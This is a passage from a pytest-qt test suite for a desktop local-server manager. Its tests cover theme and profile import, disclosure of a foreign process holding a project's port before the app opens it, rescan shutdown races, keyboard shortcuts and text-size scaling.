    """The tray can quit the app under an open question."""
    file = write_json(tmp_path / "in.json", fog())
    seams = ThemeSeams(tmp_path / "themes", to_open=str(file))
    window = own_theme_window(qtbot, built, seams)

    def quit_first(_question) -> bool:
        window.shutdown()
        return True

    window._ask_theme = quit_first

    window._import_theme_action.trigger()

    assert not (tmp_path / "themes").exists()


def profile_question_for(window: MainWindow, seams: ThemeSeams, theme) -> list[str]:
    extras = profile_module.ProfileExtras({"theme": theme.theme_id}, None, (), theme)
    assert window._confirm_profile_preferences_dialog(extras) is True
    question = seams.questions[-1]
    assert "This profile also holds preferences" in question.heading
    # One of PORTABLE_KEYS, and it was left out (LWSM-1672, 15.1).
    assert "language" in question.heading
    return [question.heading, *question.lines]


def test_a_profiles_question_names_its_theme_and_warns(qtbot, built, tmp_path) -> None:
    """LWSM-1630 § 4.13."""
    seams = ThemeSeams(tmp_path / "themes")
    seams.store.save(theme_of(harbour()))
    window = own_theme_window(qtbot, built, seams)

    said = "\n".join(profile_question_for(window, seams, theme_of(fog())))
    assert "“Fog”" in said
    assert "hard to read together" in said
    assert "replaces" not in said

    changed = theme_of(harbour(is_dark=False))
    said = "\n".join(profile_question_for(window, seams, changed))
    assert "replaces" in said
    assert "hard to read" not in said


def test_a_profiles_theme_is_not_kept_when_its_projects_are_not_saved(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1630 INV-13, a refused project save: the apply step, which is what
    keeps the theme, never runs."""
    theme = theme_of(harbour())
    folder = tmp_path / "themes"
    store = ThemeStore(folder)
    applied: list = []

    def apply(extras, _use, _on_disk) -> str:
        applied.append(extras)
        window.add_theme(extras.theme)
        return ""

    source = write_profile_with(
        tmp_path,
        [{"path": "/srv/a", "name": "a-from-profile"}],
        preferences={"theme": theme.theme_id},
        imported_theme=harbour(),
    )
    window, _ = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(source),
        save_raises=registry.RegistryError("the disk is full"),
        theme_store=store,
        confirm_profile_preferences=lambda extras: extras.theme == theme,
        apply_profile_extras=apply,
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: "the disk is full" in message_of(window), timeout=3000)

    assert applied == []
    assert not folder.exists()


# --- LWSM-1141: Open is offered only for a server this manager started --------


def test_open_is_refused_when_a_stranger_holds_the_registered_port(
    qtbot, built
) -> None:
    """LWSM-1167, reproduced. Two rows the OLD test could not tell apart.

    Both projects are in the supervisor's running set, so `set(running())` --
    what `managed` used to be -- called both of them ours and enabled Open on
    both. What actually separates them is the socket table: one port is held by
    our own child's group, the other by a stranger who got there first. Opening
    a browser on the second is localhost phishing with this app's credibility
    behind it, which is the exact thing ADR-0004 says the gate exists to stop.

    Two rows in one fixture on purpose: a one-row version cannot tell "Open is
    disabled for a stranger" from "Open is disabled", which is `CLAUDE.md`'s
    one-row-fixture trap.
    """
    opened: list = []
    asked: list = []
    window = opening_window(
        qtbot,
        built,
        [record("ours", 5005), record("theirs", 6006)],
        FakeProbe(5005, 6006, holders={5005: OUR_PID, 6006: 9999}),
        opened,
        managed=[Path("/srv/ours"), Path("/srv/theirs")],
        disclose=lambda path, holder: asked.append(path) or True,
        # Our child for "theirs" is alive and holds nothing.
        pids={Path("/srv/theirs"): OUR_PID + 1},
    )
    ours, theirs = rows_of(window)

    assert ours.open_button.isEnabled()
    theirs.open_button.click()
    assert asked == [Path("/srv/theirs")], (
        "the supervisor holds an entry for this project, but a stranger holds "
        "its port -- an entry is not evidence about who is listening, so this "
        "is exactly the row that owes a disclosure"
    )


def test_a_holder_that_cannot_be_named_is_not_offered_to_open(qtbot, built) -> None:
    """`psutil` reports no pid for another user's socket unless we are root.

    Unknown must read as not-ours. Our child is alive and a holder we cannot
    name has the port, which ADR-0004's table calls `failed` (port taken after
    the pre-flight, LWSM-1011). Open is then not offered at all, which is
    stricter than the dialog this asserted from 2026-09-06: waving the case
    through would act on the one holder we know LEAST about. `holders` being
    partial stays load-bearing.
    """
    opened: list = []
    seen: list = []
    window = opening_window(
        qtbot,
        built,
        [record("ours", 5005)],
        FakeProbe(5005, holder=None),
        opened,
        managed=[Path("/srv/ours")],
        disclose=lambda path, holder: seen.append(holder) or False,
    )

    row = rows_of(window)[0]
    assert window._controller.rows()[0].status is ProjectStatus.FAILED
    assert not row.open_button.isEnabled()
    assert row.stop_button.isEnabled(), "our live child must stay stoppable"

    row.open_button.click()

    assert seen == [] and opened == [], "an unnameable holder was acted on"


def test_open_on_a_foreign_server_discloses_the_holder_first(qtbot, built) -> None:
    """ADR-0004's actual requirement, which is disclosure and not refusal.

    `chdir()` is free, so any local process can bind a project's port and read
    as `running`. What the ADR asks is that Open "carries the same disclosure
    the Stop path does: the holder's executable path, uid, cmdline and start
    time, shown before anything opens" — never that Open be withheld.

    Restricting Open to what the supervisor spawned was LWSM-1141's INTERIM, and
    this test asserted it. It is replaced rather than deleted: the app exists to
    manage servers started at logon as much as ones it launched (user decision,
    2026-09-06), and a manager that cannot reach them manages only itself.

    Two rows, both `running`, differing only in ownership — a one-row fixture
    could not tell "the dialog fires for a stranger" from "the dialog always
    fires", which is `CLAUDE.md`'s one-row-fixture trap.
    """
    opened: list = []
    asked: list = []
    window = opening_window(
        qtbot,
        built,
        [record("ours", 5005), record("theirs", 6006)],
        FakeProbe(5005, 6006),
        opened,
        managed=[Path("/srv/ours")],
        disclose=lambda path, holder: asked.append(path) or True,
    )
    ours, theirs = rows_of(window)

    assert ours.open_button.isEnabled()
    assert theirs.open_button.isEnabled(), (
        "a foreign server the user does want to open was unreachable from the app"
    )

    ours.open_button.click()
    assert asked == [], "the app started this one, so there is nothing to disclose"

    theirs.open_button.click()
    assert asked == [Path("/srv/theirs")]
    assert len(opened) == 2


@pytest.mark.parametrize("change", ["holder", "stopped listening"])
def test_open_is_refused_when_the_row_changed_during_the_disclosure(
    qtbot, built, change
) -> None:
    """LWSM-1445: after the yes, Open re-read the row and opened whatever held
    the port then, checking neither the holder nor the status. ADR-0004 names
    the case: holder A is disclosed, A exits, B binds the port, and the
    browser opens on B. A row no longer running had nothing to open.

    The poll runs inside the dialog, as it does under a real modal one."""
    opened: list = []
    probe = FakeProbe(6006, holder=9999)
    controller_box: list = []

    def changed_while_open(path, holder) -> bool:
        controller = controller_box[0]
        if change == "holder":
            probe.holder = 7777
        else:
            probe.listening.clear()
        controller.poll_once()
        qtbot.waitUntil(
            lambda: (
                (view := controller.row(Path("/srv/theirs"))) is not None
                and (
                    view.holder_pid == 7777
                    if change == "holder"
                    else view.status not in RUNNING_STATES
                )
            ),
            timeout=2000,
        )
        return True

    window = opening_window(
        qtbot,
        built,
        [record("theirs", 6006)],
        probe,
        opened,
        managed=[],
        disclose=changed_while_open,
    )
    controller_box.append(window._controller)

    window._open_project(Path("/srv/theirs"))

    assert opened == [], "the browser opened on a server the user never saw"


def test_declining_the_disclosure_opens_nothing(qtbot, built) -> None:
    """ "Shown before anything opens" is only true if declining stops it."""
    opened: list = []
    window = opening_window(
        qtbot,
        built,
        [record("theirs", 6006)],
        FakeProbe(6006),
        opened,
        managed=[],
        disclose=lambda path, holder: False,
    )

    rows_of(window)[0].open_button.click()

    assert opened == []


def test_the_disclosure_carries_what_the_adr_names(qtbot, built) -> None:
    """The four fields are the point of the dialog. A confirmation that says
    only "are you sure?" is the security theatre `_confirm_dialog` refuses."""
    opened: list = []
    seen: list = []
    window = opening_window(
        qtbot,
        built,
        [record("theirs", 6006)],
        FakeProbe(6006, holders={6006: OUR_PID}),
        opened,
        managed=[],
        disclose=lambda path, holder: seen.append(holder) or False,
    )

    rows_of(window)[0].open_button.click()

    assert len(seen) == 1
    holder = seen[0]
    for field in ("exe", "uid", "cmdline", "started", "unit"):
        assert hasattr(holder, field), field


def test_stop_and_restart_are_offered_for_a_server_we_did_not_start(
    qtbot, built
) -> None:
    """The reported case: servers started at logon, which the app must manage.

    This asserted the opposite until 2026-09-06, and the reason it gave was
    sound at the time — both buttons were offered and could only ever fail, so
    disabling them made the control honest. What changed is that they can now
    succeed: a holder's systemd unit is an identity rather than a handle, and
    driving it breaks none of ADR-0003's rules about signalling a bare PID.

    Two rows, both `running`, differing only in ownership: a one-row fixture
    cannot tell "enabled for a stranger" from "enabled".
    """
    opened: list = []
    window = opening_window(
        qtbot,
        built,
        [record("ours", 5005), record("theirs", 6006)],
        FakeProbe(5005, 6006),
        opened,
        managed=[Path("/srv/ours")],
    )
    ours, theirs = rows_of(window)

    assert ours.stop_button.isEnabled()
    assert ours.restart_button.isEnabled()
    assert theirs.stop_button.isEnabled(), (
        "a server started at logon could not be stopped from the manager"
    )
    assert theirs.restart_button.isEnabled()
    # The row still reads `running`, and must: what changed is the ACTION, and
    # the app never lied about what it observed (ADR-0004).
    assert "running" in theirs.accessibleName()


# --- LWSM-1139: shutdown is the bounded teardown its caller documents ---------


def blocking_rescan_window(qtbot, built, tmp_path, saves: list, release):
    """A window whose rescan worker is held inside the scan until released.

    The scan is where the worker is parked rather than the writer, so the
    window is torn down while the merge has not yet been decided — which is
    the state `__main__`'s `finally` actually produces.
    """

    def held_scan(_roots):
        release.wait(timeout=10)
        return FakeScanResult(
            projects=(FakeDetected(tmp_path / "roots" / "web", "web"),)
        )

    def fake_save(path, merged, *, load) -> None:
        saves.append((path, list(merged), load))

    controller = build_controller(built, [], FakeProbe())
    files = registry.ProjectsFile(
        tmp_path / "projects.json",
        save=fake_save,
    )
    context = mergetask.RescanContext(
        roots=(tmp_path / "roots",),
        scan=held_scan,
        now=lambda: "2026-08-14T09:00:00Z",
    )
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        rescan=context,
        projects_file=files,
        load=RegistryMissing("first run"),
        confirm_first_run=accept_all,
    )
    qtbot.addWidget(window)
    return window


def test_a_rescan_landing_after_shutdown_writes_nothing(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """The half that costs the user something: `_apply_rescan` writes
    `projects.json` and calls `set_records` on the controller, so a merge
    arriving after teardown saved over the project list on the way out.

    INV-16's race, one pool along — and it cannot be closed by disconnecting,
    because a `QMetaCallEvent` already posted is dispatched regardless of any
    later disconnect (LWSM-1098).

    Dies on removing the `_stopped` guard from `_on_rescan_done`.
    """
    monkeypatch.setattr(mainwindow, "RESCAN_STOP_WAIT_MS", 50)
    release = threading.Event()
    saves: list = []
    window = blocking_rescan_window(qtbot, built, tmp_path, saves, release)
    try:
        window._rescan_button.click()
        qtbot.waitUntil(lambda: window._rescan_in_flight, timeout=2000)

        window.shutdown()
        release.set()
        # The worker is off the pool the window still knows about, so wait on
        # the delivery instead: three spins of the loop is more than the queued
        # slot needs and does not depend on a duration (§ T4).
        for _ in range(3):
            qtbot.wait(50)

        assert saves == [], "a rescan wrote the project list after shutdown"
    finally:
        release.set()
        assert wait_for_abandoned_pools(5000) == 0


def test_a_note_for_a_rescan_already_running_is_kept(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1605 (review row 13.3). `start_rescan(note)` kept the note only
    for a scan it started itself, so a caller's note (a folder that could not
    be remembered) arriving while a scan ran was dropped.

    Dies on dropping it."""
    release = threading.Event()
    saves: list = []
    window = blocking_rescan_window(qtbot, built, tmp_path, saves, release)
    try:
        window._rescan_button.click()
        qtbot.waitUntil(lambda: window._rescan_in_flight, timeout=2000)
        window.start_rescan("The folder could not be remembered.")
        release.set()
        qtbot.waitUntil(lambda: not window._rescan_in_flight, timeout=5000)
        assert "The folder could not be remembered." in message_of(window)
    finally:
        release.set()
        window.shutdown()


def test_a_rescan_stuck_on_a_dead_mount_gives_up_and_drops_its_late_result(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1589. The scanner's 20 s budget is checked between steps, so a
    `scandir` or `resolve()` on a hard-mounted share whose server is down
    blocks for as long as the server stays down. Rescan then stayed greyed out
    for the session, with nothing said. The window gives up on the worker,
    says why, and a result arriving afterwards is dropped: it was merged from
    records the user may since have edited.

    Dies on removing the give-up timer, or on applying the late result."""
    monkeypatch.setattr(mainwindow, "MERGE_GIVE_UP_MS", 100)
    release = threading.Event()
    saves: list = []
    window = blocking_rescan_window(qtbot, built, tmp_path, saves, release)
    try:
        window._rescan_button.click()
        qtbot.waitUntil(lambda: not window._rescan_in_flight, timeout=3000)
        assert window._rescan_button.isEnabled()
        assert "stopped answering" in message_of(window)

        release.set()
        for _ in range(3):
            qtbot.wait(50)
        assert saves == [], "the abandoned rescan wrote the project list"

        run_rescan(qtbot, window)
        assert len(saves) == 1, "a fresh Rescan after giving up did not run"
    finally:
        release.set()
        window.shutdown()
        assert wait_for_abandoned_pools(5000) == 0


def test_the_rescan_pool_is_unparented_when_the_wait_times_out(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """`__main__` states the rescan worker "gets the same bounded wait rather
    than being left to `~QThreadPool`, which joins with no timeout at all".

    Logging the word "abandoning" and returning does not do that: the pool stays
    parented to the window, so its destructor runs the unbounded join anyway and
    the claim is false. Abandoning it means `abandon_pool` — the same mechanism
    `ProjectController.stop()` uses, so `exit_without_waiting_for_abandoned_pools`
    covers both.

    Dies on removing the `abandon_pool(pool)` call from `shutdown()`.
    """
    monkeypatch.setattr(mainwindow, "RESCAN_STOP_WAIT_MS", 50)
    release = threading.Event()
    saves: list = []
    window = blocking_rescan_window(qtbot, built, tmp_path, saves, release)
    pool = window._rescan_pool
    try:
        window._rescan_button.click()
        qtbot.waitUntil(lambda: window._rescan_in_flight, timeout=2000)

        window.shutdown()

        assert pool.parent() is None, (
            "the abandoned pool is still owned by the window, so ~QThreadPool "
            "will join it with no timeout at destruction"
        )
        assert window._rescan_pool is None, "a second shutdown would wait again"
        assert wait_for_abandoned_pools(0) == 1, "the pool was dropped, not held"
    finally:
        release.set()
        assert wait_for_abandoned_pools(5000) == 0


def test_the_rescan_signaller_is_unparented_with_the_pool(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """The abandoned task emits on this, and it is a child of the window.

    So the window's destructor destroys it, possibly while the pool thread the
    wait just gave up on is inside `emit()` — a C++ use-after-free, which the
    task's catch-all cannot see because it is not an exception (LWSM-1233).
    Parentless, its lifetime follows the Python references the running task
    holds.

    The pool beside it has had this since LWSM-1139; the signaller did not.
    Dies on `abandon_pool(pool)` without the signaller.
    """
    monkeypatch.setattr(mainwindow, "RESCAN_STOP_WAIT_MS", 50)
    release = threading.Event()
    saves: list = []
    window = blocking_rescan_window(qtbot, built, tmp_path, saves, release)
    try:
        window._rescan_button.click()
        qtbot.waitUntil(lambda: window._rescan_in_flight, timeout=2000)
        signals = window._rescan_signals
        assert signals is not None, "the rescan is in flight, so it has one"

        window.shutdown()

        assert signals.parent() is None, (
            "the window still owns the object an abandoned task emits on"
        )
    finally:
        release.set()
        assert wait_for_abandoned_pools(5000) == 0


# --- LWSM-1040: keyboard-first navigation ------------------------------------


def keyboard_window(qtbot, built, names, listening=(), show=False, managed=None):
    """A window with one row per name, UNSHOWN unless a test asks.

    Three rows wherever a test counts them, never two. A number key selecting
    the Nth project cannot be told apart from one selecting the first or the
    last against a two-row list — the one-row-fixture trap this file has been
    caught by twice, one position along.

    Unshown is the default on purpose rather than to save a call. Every row of
    an unshown window reports `isVisible() is False`, so a test that shows the
    window cannot tell `isHidden` from `isVisible` in the number-key handler
    and a mutant swapping them survives. `setFocus` still records the window's
    focus widget while it is hidden, which is what those tests assert on; only
    `hasFocus`, which needs an ACTIVE window, forces a `show()`.
    """
    records = [record(name, 3000 + i) for i, name in enumerate(names)]
    # Ownership is per test, and both directions matter. Stop is offered only
    # for a project this manager started (LWSM-1197), so a test about Stop has
    # to claim one — and holding a live child for a project whose port is
    # unbound derives `starting` (LWSM-1202), which disables Start, so a test
    # about Start must NOT claim it.
    window, controller = window_for(
        qtbot, built, records, FakeProbe(*listening), managed=managed
    )
    if show:
        with qtbot.waitExposed(window):
            window.show()
    return window, controller


def shown_names(window: MainWindow) -> list[str]:
    """The names still on screen, in the order the user reads them."""
    return [row._name.text() for row in window._ordered_rows() if not row.isHidden()]


def test_slash_reaches_the_filter_from_a_focused_row(qtbot, built) -> None:
    """Pressed on a row, not on the window: that is where focus actually is.

    A row ignores the key, Qt walks it up the parent chain, and the window's
    handler takes it. Sending it to the window directly would prove the handler
    exists and nothing about whether a user can reach it.
    """
    window, _ = keyboard_window(qtbot, built, ["alpha", "beta", "gamma"], show=True)
    row = window._ordered_rows()[1]
    row.setFocus()
    qtbot.waitUntil(row.hasFocus, timeout=2000)

    qtbot.keyClick(row, Qt.Key.Key_Slash)

    assert window._filter.hasFocus(), (
        "`/` on a focused row must propagate to the window and focus the filter"
    )


def test_the_filter_is_a_case_insensitive_substring_of_the_name(qtbot, built) -> None:
    """Both properties in one fixture, because each hides the other's failure.

    Every letter of the fixture is load-bearing, and two mutants proved it.

    The names are MIXED case because real ones are — `LottoTracker`,
    `Ants_Projects_Hub_Website`. `BeTa` is typed in a third case again, so
    dropping `casefold()` from EITHER side leaves nothing matching: the needle
    alone reaches `beta`, which `BetaSite` and `MyBETA` do not contain, and the
    name alone reaches `betasite`, which `BeTa` does not.

    `MyBETA` also puts the match at the END of a name, so a `startswith` that
    called itself a substring match returns one row instead of two. An earlier
    fixture read `alpha/beta/betamax`, and the missing-`casefold()` mutant
    survived it twice — the second time because `eta` sits inside `BetaSite`
    in lower case whatever the surrounding letters do.
    """
    window, _ = keyboard_window(qtbot, built, ["Alpha", "BetaSite", "MyBETA"])

    qtbot.keyClicks(window._filter, "BeTa")

    assert shown_names(window) == ["BetaSite", "MyBETA"], (
        "expected both names containing 'beta' in any case, from either end"
    )


def test_escape_clears_the_filter_from_inside_the_filter(qtbot, built) -> None:
    """From inside it, because that is the case that could fail.

    Escape works here only because QLineEdit ignores it and lets it reach the
    window. Pressing it on a row would pass against a handler the filter box
    swallows, which is the arrangement a user typing a search never meets.
    """
    window, _ = keyboard_window(qtbot, built, ["alpha", "beta", "gamma"])
    qtbot.keyClicks(window._filter, "alp")
    assert shown_names(window) == ["alpha"], "precondition: the list is narrowed"

    qtbot.keyClick(window._filter, Qt.Key.Key_Escape)

    assert window._filter.text() == "", "Escape must empty the box, not only the list"
    assert shown_names(window) == ["alpha", "beta", "gamma"]


def test_a_number_key_counts_the_rows_still_on_screen(qtbot, built) -> None:
    """The two halves pinned against each other, because either alone is weak.

    Unfiltered, `2` landing on `beta` is satisfied by counting the dict, the
    layout or the controller's own order — all three agree, so the assertion
    cannot tell them apart. Under a filter they stop agreeing: `beta` is hidden,
    and only a count over the rows still shown puts `delta` under `2`.
    """
    window, _ = keyboard_window(qtbot, built, ["alpha", "beta", "gamma", "delta"])
    rows = window._ordered_rows()

    qtbot.keyClick(rows[0], Qt.Key.Key_2)
    assert window.focusWidget() is rows[1], "unfiltered, 2 is the second project"

    qtbot.keyClicks(window._filter, "l")
    assert shown_names(window) == ["alpha", "delta"], "precondition: beta is hidden"

    qtbot.keyClick(rows[0], Qt.Key.Key_2)
    assert window.focusWidget() is rows[3], (
        "filtered, 2 must be the second VISIBLE project, not the second row"
    )


def test_the_single_key_shortcuts_can_be_turned_off(qtbot, built) -> None:
    """LWSM-1475, WCAG 2.1.4: speech input saying "one" or "slash" must not
    move the focus. Off, `/` and the number keys do nothing; on again, both
    work — pinned in one test so a switch that disables everything, or
    nothing, fails one half. Escape is not a character key and stays.
    """
    window, _ = keyboard_window(qtbot, built, ["alpha", "beta", "gamma"], show=True)
    rows = window._ordered_rows()
    assert window.single_key_shortcuts() is True, "on by default"

    window.set_single_key_shortcuts(False)
    rows[0].setFocus()
    qtbot.waitUntil(rows[0].hasFocus, timeout=2000)
    qtbot.keyClick(rows[0], Qt.Key.Key_2)
    qtbot.keyClick(rows[0], Qt.Key.Key_Slash)
    assert window.focusWidget() is rows[0], "off, neither key may move the focus"

    window.set_single_key_shortcuts(True)
    qtbot.keyClick(rows[0], Qt.Key.Key_2)
    assert window.focusWidget() is rows[1], "on again, 2 jumps"
    qtbot.keyClick(rows[1], Qt.Key.Key_Slash)
    assert window.focusWidget() is window._filter, "on again, / reaches the filter"


def test_the_shortcuts_switch_is_taken_from_the_constructor(qtbot, built) -> None:
    """The stored choice reaches the window at start, not only from the
    dialog."""
    controller = build_controller(built, [record("alpha", 3000)], FakeProbe())
    window = MainWindow(controller, Theme.default(), [], single_key_shortcuts=False)
    qtbot.addWidget(window)

    assert window.single_key_shortcuts() is False


def test_a_number_key_past_the_end_of_the_list_does_nothing(qtbot, built) -> None:
    """Three rows, `9` pressed. The focused row must not move and nothing may
    raise — an index off the end of the visible list is the ordinary case for a
    user who has just filtered the list down to one."""
    window, _ = keyboard_window(qtbot, built, ["alpha", "beta", "gamma"])
    row = window._ordered_rows()[0]
    row.setFocus()

    qtbot.keyClick(row, Qt.Key.Key_9)

    assert window.focusWidget() is row


def test_a_digit_typed_into_the_filter_filters_and_does_not_jump(qtbot, built) -> None:
    """The rule that lets the two mechanisms share one keyboard.

    A QLineEdit consumes a digit, so the window's handler never sees it. No
    guard in the handler says so, which is exactly why it needs a test: the
    behaviour rests on Qt's propagation rather than on a line anyone wrote.
    """
    window, _ = keyboard_window(qtbot, built, ["alpha", "beta", "gamma"], show=True)
    window._filter.setFocus()
    qtbot.waitUntil(window._filter.hasFocus, timeout=2000)

    qtbot.keyClick(window._filter, Qt.Key.Key_1)

    assert window._filter.text() == "1", "the digit must be typed, not swallowed"
    assert window._filter.hasFocus(), "focus must not have jumped to a row"


def test_enter_starts_the_focused_project_and_not_another(qtbot, built) -> None:
    """Enter on the SECOND of three, so a handler wired to the wrong row fails.

    Asserted against the controller rather than the button, because clicking
    the right button on the wrong project is a bug this file has shipped before
    and a button-level assertion cannot see it.
    """
    window, controller = keyboard_window(qtbot, built, ["alpha", "beta", "gamma"])
    started: list[Path] = []
    controller.start_project = started.append
    row = window._ordered_rows()[1]

    qtbot.keyClick(row, Qt.Key.Key_Return)

    assert started == [Path("/srv/beta")], f"Enter started {started}"


def test_enter_stops_a_running_project(qtbot, built) -> None:
    """The other half of one key, and it is not symmetrical with the first.

    Enter clicks whichever of Start and Stop is enabled, so this passes only if
    `_apply_button_state`'s running case is what the key press reads. A test of
    the stopped case alone would leave the branch that picks Stop unexecuted.
    """
    window, controller = keyboard_window(
        qtbot,
        built,
        ["alpha", "beta", "gamma"],
        listening=(3001,),
        managed=[Path("/srv/beta")],
    )
    stopped: list[Path] = []
    controller.stop_project = lambda path, **_kw: stopped.append(path)
    row = window._ordered_rows()[1]
    assert row.stop_button.isEnabled(), "precondition: beta reads as running"

    qtbot.keyClick(row, Qt.Key.Key_Return)

    assert stopped == [Path("/srv/beta")], f"Enter stopped {stopped}"


def test_enter_does_nothing_while_a_project_is_in_transition(qtbot, built) -> None:
    """Both buttons are disabled during the overlay, and Enter must inherit
    that rather than restate it. A second Stop while one is in flight signals a
    group whose leader may already be reaped."""
    window, controller = keyboard_window(qtbot, built, ["alpha", "beta", "gamma"])
    row = window._ordered_rows()[1]
    row.start_button.setEnabled(False)
    row.stop_button.setEnabled(False)
    started: list[Path] = []
    stopped: list[Path] = []
    controller.start_project = started.append
    controller.stop_project = lambda path, **_kw: stopped.append(path)

    qtbot.keyClick(row, Qt.Key.Key_Return)

    assert started == [] and stopped == [], (
        "Enter must not act through a disabled button"
    )


def test_filtering_hides_rows_rather_than_rebuilding_them(qtbot, built) -> None:
    """INV-13, applied to the one control where the user is certainly typing.

    A filter that tore rows down and rebuilt them would drop keyboard focus on
    every keystroke, and `design-accessibility.md § Accessibility` says the
    app never steals focus from what the user is reading.
    """
    window, _ = keyboard_window(qtbot, built, ["alpha", "beta", "gamma"])
    before = window._ordered_rows()

    qtbot.keyClicks(window._filter, "alp")
    qtbot.keyClick(window._filter, Qt.Key.Key_Escape)

    assert window._ordered_rows() == before, "the row widgets must be the same objects"


def test_reading_the_row_order_leaves_no_layout_item_wrapper_behind(
    qtbot, built
) -> None:
    """LWSM-1395. `QLayout.itemAt` hands back a `QWidgetItem` whose Python
    wrapper PySide keeps alive after Qt frees the item with its row. When Qt
    later puts a new object at that address, PySide returns the stale wrapper
    for it: CI run 37677757417 got a `QWidgetItem` back from `addMenu`.

    The wrappers are found through the rows layout, which is what keeps them
    alive, and never dereferenced: one whose item is already freed would crash
    the run rather than fail this test."""
    window, _ = keyboard_window(qtbot, built, ["alpha", "beta", "gamma"])

    rows = window._ordered_rows()

    assert len(rows) == 3
    # Zero, not "no more than before": building the window reads the order
    # too, and a second read reuses the wrappers the first one left.
    held = [
        obj
        for obj in gc.get_referents(window._rows_layout)
        if isinstance(obj, QWidgetItem)
    ]
    assert held == [], "reading the rows left QWidgetItem wrappers alive"


def test_a_project_scanned_under_an_active_filter_stays_hidden(qtbot, built) -> None:
    """A rescan lands rows into a list the user has already narrowed.

    Without the re-apply in `_sync_rows` the new project appears regardless of
    the filter, which is a list that grows while the user is reading it.
    """
    window, controller = keyboard_window(qtbot, built, ["alpha", "beta"])
    qtbot.keyClicks(window._filter, "alp")
    assert shown_names(window) == ["alpha"], "precondition"

    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.set_records(
            [record("alpha", 3000), record("beta", 3001), record("gamma", 3002)]
        )
    qtbot.wait(50)

    assert shown_names(window) == ["alpha"], "the new project must respect the filter"


def test_the_filter_box_carries_an_accessible_name_of_its_own(qtbot, built) -> None:
    """`§ O8`: every interactive widget lands with an accessible name.

    Not the placeholder, which is the trap. A placeholder is erased by the
    first keystroke, so a box named only that way is announced correctly right
    up until the moment it holds something worth announcing.
    """
    window, _ = keyboard_window(qtbot, built, ["alpha", "beta", "gamma"])

    qtbot.keyClicks(window._filter, "alp")

    assert window._filter.accessibleName().strip(), "the filter box is unnamed"
    assert window._filter.accessibleName() != window._filter.placeholderText()
    # And the hint must exist at all. The inequality above holds against an
    # EMPTY placeholder, so deleting it passed the whole suite (LWSM-1192).
    assert window._filter.placeholderText().strip(), "the filter box lost its hint"


# --- LWSM-1032: the text size the user actually reads -------------------------


def text_heights(row) -> dict[str, int]:
    """What each part of the row would PAINT at, not what it was allotted.

    `fontMetrics()` is the metric the widget draws with. Every earlier test of
    this path asserted a width the row DERIVED from its own font — which grows
    whether or not the text does, and is what let the defect below ship.
    """
    return {
        "state": row._state.fontMetrics().height(),
        "name": row._name.fontMetrics().height(),
        "port": row._port.fontMetrics().height(),
        "start": row.start_button.fontMetrics().height(),
        "open": row.open_button.fontMetrics().height(),
    }


@pytest.fixture
def app_font() -> Iterator[None]:
    """Restore the application font, which is process-wide and outlives a test."""
    app = QApplication.instance()
    assert app is not None
    original = app.font()
    yield
    app.setFont(original)


def double_the_application_font() -> None:
    app = QApplication.instance()
    assert app is not None
    font = app.font()
    font.setPointSizeF(font.pointSizeF() * 2)
    app.setFont(font)


def test_a_text_size_change_reaches_the_text_and_not_only_the_column(
    qtbot, built, app_font
) -> None:
    """`§ O8` clause 4 / `design-accessibility.md § Accessibility`'s 100-200 % control.

    LWSM-1119 found that the window's style sheet stops an application font
    change at the window: QStyleSheetStyle resolves a font onto every
    descendant, which marks it set, so no `FontChange` reaches a row. It fixed
    the window-to-row hop and left the row-to-cell hop, which fails for exactly
    the same reason — measured 2026-08-19: at 200 % the state column widened
    from 53 px to 103 px while every label and button stayed at 9 pt.

    So the assertion is on `fontMetrics()`, the metric the widget paints with.
    Three tests already covered this path and all three read a width the row
    derives from its OWN font, which grows either way. A control that enlarges
    the columns and not the words is worse than no control at all for the user
    it exists for.
    """
    window, _ = window_for(qtbot, built, [record("alpha", 5005)], FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()
    row = rows_of(window)[0]
    before = text_heights(row)

    double_the_application_font()
    qtbot.wait(50)

    after = text_heights(row)
    stalled = [part for part, height in after.items() if height <= before[part]]
    assert not stalled, (
        f"{stalled} did not grow with the application font "
        f"(before={before}, after={after}) — the text size control moves the "
        "layout and not the text"
    )


def test_the_filter_box_grows_with_the_text_too(qtbot, built, app_font) -> None:
    """The chrome is not exempt. The filter box is the one control a magnifier
    user reaches for first (LWSM-1040), and it sits outside the row loop that
    LWSM-1119's fix walked — so a fix that only re-pushes the font to rows
    leaves the box the user is typing into at 9 pt."""
    window, _ = window_for(qtbot, built, [record("alpha", 5005)], FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()
    before = window._filter.fontMetrics().height()

    double_the_application_font()
    qtbot.wait(50)

    assert window._filter.fontMetrics().height() > before


def test_a_row_added_after_the_change_is_born_at_the_new_size(
    qtbot, built, app_font
) -> None:
    """A rescan creates rows after the change, so the list holds rows built on
    both sides of it and they must render at the same size.

    Measured 2026-08-19, and the direction is the opposite of the guess: a
    fresh row is ALREADY correct at 33 px, because it inherits from a parent
    whose font is explicitly set, while the row that existed at the time was
    the stale one at 17 px. So this locks the agreement rather than the new
    row — which is the property a user sees, a list where half the rows are
    half the size being the visible symptom either way round."""
    window, controller = window_for(qtbot, built, [record("alpha", 5005)], FakeProbe())
    with qtbot.waitExposed(window):
        window.show()
    double_the_application_font()
    qtbot.wait(50)
    grown = text_heights(rows_of(window)[0])["state"]

    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.set_records([record("alpha", 5005), record("beta", 5006)])
    qtbot.wait(50)

    fresh = [row for row in rows_of(window) if row._name.text() == "beta"][0]
    assert text_heights(fresh)["state"] == grown, (
        "a row created after the text-size change was born at the old size"
    )


# --- LWSM-1032: the in-app text-size control ----------------------------------


def scaled_window(qtbot, built, **kwargs):
    controller = build_controller(built, [record("alpha", 5005)], FakeProbe(5005))
    window = MainWindow(controller, Theme.default(), [], **kwargs)
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    return window, controller


def test_the_bar_offers_every_step_of_the_text_size_range(
    qtbot, built, app_font
) -> None:
